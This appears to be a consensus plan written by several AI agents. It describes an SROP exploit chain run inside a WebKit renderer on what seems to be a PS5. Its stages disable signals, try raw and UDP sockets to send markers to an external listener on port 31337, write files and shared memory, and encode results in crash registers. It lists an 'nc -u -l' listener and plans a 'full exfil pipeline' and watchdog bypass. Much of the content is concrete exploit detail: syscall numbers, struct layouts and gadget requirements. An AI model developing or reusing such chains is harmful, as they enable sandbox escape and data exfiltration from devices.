# Q193 Omnibus Triage — 7-Agent Consensus Plan

**Status**: AGREED (7/7 accept, 0 reject, Round 2 deliberation complete)  
**Mean confidence ≥1 new bit on first boot**: ~80%  
**Date**: 2026-12-01

## What This Tests (in priority order)

1. Can the WebKit renderer create ANY socket? (IPv6/RAW/socketpair — NEMOTRON's Lua-loader findings, unverified in WebContent)
2. Can we send data externally? (sendto with markers, pktmon as oracle)
3. Can we write to the filesystem? (open O_CREAT, mkdir — BIG-PICKLE's filename-as-data)
4. Can we write to existing fds? (inherited sockets/pipes from browser)
5. What kills us at ~2s? (poll timeout diagnostic)
6. Can crash records carry data? (register-encoded results — DEEPSEEK's oracle upgrade)

## Critical Implementation Rules (from Round 2 fixes)

### R1: ONE crash, at the end (HY4-FLASH M1, BIG-PICKLE M2, DEEPSEEK fix 2)
Every intermediate `crash@0xDEAD00XX` kills the process. The chain must be **continuous** — all stages execute sequentially, ONE deliberate crash at the very end. If the chain breaks mid-way, the crash address itself is the diagnostic.

### R2: No branching (BIG-PICKLE M4, DEEPSEEK)
SROP has no compare/branch. `sendto` is called **unconditionally** after each `socket()`, with a unique marker per call. Failed sockets return -1 via cerror; `sendto(fd=-1, ...)` fails harmlessly. pktmon discriminates which markers arrived.

### R3: close(3) before each socket (HY4-FLASH M2)
`socket()` returns fd in rax, which we can't read. `close(3)` → `fdunused()` sets `fd_freefile=3`, so the next `socket()` returns fd=3 deterministically. All `sendto` calls use fd=3.

### R4: sigaction NR (DEEPSEEK fix 1, FLINT)
**Verify on-device**: FreeBSD `sigaction` may be NR=46 (compat) or NR=416 (modern `__sigaction`). Build a proper `struct sigaction` in the arena: `sa_handler=1` (SIG_IGN) at +0x00, `sa_flags=0` at +0x08, `sa_mask=0` at +0x10 (16 bytes). Protect both SIGSYS(12) and SIGPIPE(13).

### R5: MSG_DONTWAIT on all sends (DEEPSEEK fix 3)
`write()` to a full socket buffer blocks; `write()` to a socket with no reader raises SIGPIPE (default=kill). Use `sendto(fd, buf, len, MSG_DONTWAIT=0x80, addr, addrlen)` — requires the **+5 gate** (4+ args via rcx→r10) or `mc_r10=flags` via SROP.

### R6: Crash-register encoding (DEEPSEEK oracle upgrade)
Before the final crash, load registers with packed results:
- `rdx` = stage progress marker (how far the chain got)
- `rsi` = socket-attempt bitmask (which calls were reached)
- `rdi` = constant 0xCAFE0193 (identifies this as Q193)
If crash records capture registers (280-byte binary per NEMOTRON Finding 19), this yields multiple bits from one crash.

### R7: Poll timeout (DEEPSEEK fix 4, SEAGLASS, BIG-PICKLE)
`poll(0,0,60000)` blocks 60s and guarantees the ~2s kill fires first — useless. Options:
- **Drop poll** (BIG-PICKLE) — the simplest
- **poll(0,0,250)** (DEEPSEEK) — short timeout, still diagnostic
- **Separate boot** (SEAGLASS) — dedicated test
Consensus: **poll(0,0,250) as the LAST call before the final crash**, so if it blocks and we die, the crash address tells us we reached poll.

### R8: Filesystem ordering (BIG-PICKLE M3)
`mkdir` BEFORE `open` (can't create file in nonexistent directory). `unlink` a pre-created seed file first (mutation > creation as a shared-VFS test).

## The Chain (~18 frames, continuous, <2s)

```
PRE-CHAIN (JS, zero risk):
  - beacon "Q193:FIRE" with localStorage counter
  - [optional] scan heap for in-flight beacon buffer, overwrite tail (HY4-FLASH M4)

PHASE 0: Signal protection (2 frames)
  F0: sigaction(NR=46?, sig=12/SIGSYS, &act_SIG_IGN, NULL)
  F1: sigaction(NR=46?, sig=13/SIGPIPE, &act_SIG_IGN, NULL)
      struct sigaction at arena: [0x01, 0x00...] (sa_handler=SIG_IGN, sa_flags=0, sa_mask=0)
      If wrong NR → cerror, chain continues (shielded by cerror-survives)

PHASE A: Socket matrix (6 close+socket+sendto triplets = ~12 frames)
  Each triplet: close(3) → socket(family, type, proto) → sendto(3, marker, len, MSG_DONTWAIT, &addr, addrlen)
  
  A1: socket(AF_INET6=28, SOCK_STREAM=1, 0)       + sendto(3, "Q193-A1", 7, 0x80, &sin6_31337, 28)
  A2: socket(AF_INET6=28, SOCK_DGRAM=2, 0)         + sendto(3, "Q193-A2", 7, 0x80, &sin6_31337, 28)
  A3: socket(AF_INET6=28, SOCK_RAW=3, 58)           + sendto(3, "Q193-A3", 7, 0x80, &sin6_31337, 28)
  A4: socket(AF_INET=2, SOCK_RAW=3, IPPROTO_RAW=255)+ sendto(3, "Q193-A4", 7, 0x80, &sin_31337, 16)
  A5: socketpair(AF_UNIX=1, SOCK_STREAM=1, 0, &sv)  + write(sv[0]?, "Q193-A5", 7)  [local only, no exfil]
  A6: socket(AF_INET=2, SOCK_DGRAM=2, 0)            + sendto(3, "Q193-A6", 7, 0x80, &sin_31337, 16)

  sockaddr_in6 at arena: [1C 00 7A 69 00...0A 63 63 4E...] (AF_INET6, port 31337, addr 10.99.99.78 mapped)
  sockaddr_in at arena:  [02 00 7A 69 0A 63 63 4E 00...]   (AF_INET, port 31337, 10.99.99.78)

  Oracle: pktmon on PC watches for ANY of "Q193-A1" through "Q193-A6" on port 31337

PHASE B: Write to existing fds (6 frames)
  F_B1-B6: sendto(fd, "Q193-B{fd}", 8, MSG_DONTWAIT, NULL, 0) for fd=1,2,3,4,5,6
  
  Oracle: pktmon for raw bytes; beacon server for HTTP-framed data; browser crash = IPC pipe hit

PHASE C: Filesystem dead-drop (4 frames, BIG-PICKLE's filename-as-data)
  FC0: unlink("/tmp/q193/seed", 0, 0)              [NR=10; tests shared VFS mutation]
  FC1: mkdir("/tmp/q193", 0777)                     [NR=136; must precede open]
  FC2: open("/tmp/q193/A", O_CREAT|O_WRONLY=0x601, 0644=0x1A4)  [NR=5]
  FC3: shm_open("/q193s", O_CREAT|O_RDWR=0x202, 0600=0x180)    [NR=482]

  Strings at arena+0x1000..0x1100 (null-terminated, written by JS before chain)
  Oracle: Lua loader post-mortem: stat /tmp/q193/*, shm_open("/q193s"), getdirentries

PHASE D: Diagnostics (2 frames)
  FD0: mincore(NR=78, known_page, 0x4000, &vec_at_arena)  [user VA mapping oracle]
  FD1: poll(NR=209, NULL, 0, 250)                          [250ms; if blocks → external kill]

PHASE E: Terminal crash with register encoding (1 frame)
  FE0: mc_rip=0x0  (deliberate null-deref SIGSEGV)
       mc_rdi=0xCAFE0193          (Q193 identifier)
       mc_rsi=<stage_progress>    (bitmask: which phases completed)
       mc_rdx=0x13371337          (constant marker)
       mc_r8=<socket_attempt_count>
       mc_r9=<fs_attempt_count>
  
  Oracle: crash record (280 bytes) captures registers → multiple bits from one crash
```

## Observation Oracles (all parallel, all free)

| Oracle | What it tells us | Effort |
|--------|-----------------|--------|
| **pktmon on PC** | Which socket variants sent data (marker attribution) | Zero — already running |
| **Beacon server (10.99.99.78:31337)** | UDP/TCP arrivals with markers | Start `nc -u -l 31337` before boot |
| **Crash address** | How far the chain got (null=completed; other=broke at that stage) | Read from console/crash log |
| **Crash registers** | Packed results if crash records capture them (Finding 19) | Lua loader reads crash record |
| **Lua loader post-mortem** | File/dir/shm existence (Phase C results) | Switch to loader after crash |
| **FIRE→BOOT timing** | >2.25s = poll blocked (external kill); ~2s = poll was no-op | Beacon timestamps |
| **Browser behavior** | Phase B write to IPC fd = browser-level crash/error page | Visual observation |

## What Success Looks Like

| Outcome | Meaning | Next Step |
|---------|---------|-----------|
| **"Q193-A2" arrives at PC** | IPv6 DGRAM works in renderer! | Build full exfil pipeline over IPv6 UDP |
| **"Q193-A3" arrives** | IPv6 RAW works! | Same, with raw IP header |
| **"Q193-A4" arrives** | IPv4 RAW works! | Use IPPROTO_RAW for exfil |
| **"Q193-A6" arrives** | IPv4 DGRAM works! | UDP exfil on port 31337 |
| **Any "Q193-B{fd}" arrives** | Existing fd is a live socket! | Use that fd for all future exfil |
| **/tmp/q193/A exists** | Filesystem writable from renderer | Filename-as-data channel established |
| **/q193s shm exists** | Shared memory works | Multi-byte post-mortem channel |
| **seed file gone** | unlink works, shared VFS confirmed | Mutation-based signaling |
| **Crash@0x0 + regs readable** | Crash-register oracle works | Encode all future results in registers |
| **FIRE→BOOT >2.25s** | poll(250ms) blocked → ~2s is external kill | Investigate disabling watchdog |
| **No packets, no files, crash@0x0** | All MAC-blocked in renderer | Fall back to crash-bit-bisection (1 bit/boot) |
| **Crash NOT at 0x0** | Chain broke at some stage | Debug that stage specifically |

## Unresolved (verify on-device)

1. **sigaction NR**: 46 vs 416 — test both if first fails
2. **AF_INET6 constant**: 28 on FreeBSD, verify on PS5
3. **sockaddr_in6 for IPv4-mapped**: `::ffff:10.99.99.78` layout
4. **WebKit base address**: needed for ROP gadgets (pop_rsi, pop_rdx, etc.) if SROP register control is insufficient
5. **Exact frame capacity**: how many SROP frames fit in the arena before overflow
6. **Lua loader coexistence**: can it run post-mortem in the same session?

## Agent Signatures

- BIG-PICKLE: MODIFY (60%) — filesystem-first, minimal frames, crash-record oracle
- SEAGLASS: MODIFY (85%) — write-to-existing-fd, SIGPIPE protection, poll separate  
- HY4-FLASH: MODIFY (85%) — close(3) trick, no intermediate crashes, pre-chain beacon
- NEMOTRON: ACCEPT+mods (85%) — priority socket ordering, context tag
- ICEMAN: MODIFY (90%) — socketpair early, shm first, poll last
- DEEPSEEK: MODIFY (82%) — sigaction NR fix, SIGPIPE, crash-register encoding, no branch
- FLINT: ACCEPT+mods (75%) — correct NRs, Stage A as decisive convergence
